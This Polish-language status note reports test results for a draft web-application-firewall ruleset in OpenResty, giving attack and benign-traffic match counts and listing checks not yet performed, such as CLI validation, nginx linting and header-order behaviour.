- Wyniki: draft ruleset (41 + 10 reguł) poprawny; 33/33 ataki = dokładne `expect` w OpenResty na pełnym rulesecie; 34. przypadek (`xmr-body-address-javascript-uri`) oraz 9 payloadów z 06 §5.3 w brzmieniu 06 uruchomione tylko z regułami 2605/2606 (pełny ruleset dla nich: do powtórzenia); offline 15 przypadków
  z 2606/2608 → `skipped` (M-5); benign: 19 moich + 15 z 06 §5.1 + 45 istniejących + 8 000 losowych → 0 dopasowań;
  istniejące 99 ataków → listy dopasowań bez zmian; w `enforce` wszystkie fixture'y → `allow` (reguły experimental);
  max `score_total` 25.
- Fixture'y: `aie.tools.waf_cli.validate_request`, `_looks_like_credential`, `CASE_NAME` (z Pythona) → 0 błędów;
  lint z `rules_validate` (krótkie wartości < 3, brak `lowercase` przy `contains`) odtworzony w Pythonie → 0.
- Źródło `flask_wtf.csrf.CSRFProtect.protect` w `.venv` (H-1).

**Niesprawdzone**:
- `aie waf rules-validate` / `score-test` / `fp-report` na drafcie: nie istnieje on w repo, a wrapper `luajit`
  nie widział plików spoza projektu.
- `aie nginx lint` / `openresty -t` dla szkicu `map` (§2.2) i zmiany `public.conf` (§2.5).
- Kolejność nagłówków w odpowiedzi bramki i zachowanie przeglądarek (H-1) — wymaga I-3/I-6.
- `cloudflared` a `chunked` (2604); rozmiary body `/d/<t>/session` (M-3); dzielenie po `;` w Werkzeug.
- Brak żywego ruchu: trasy `/checkout` i `/o/*` jeszcze nie istnieją.
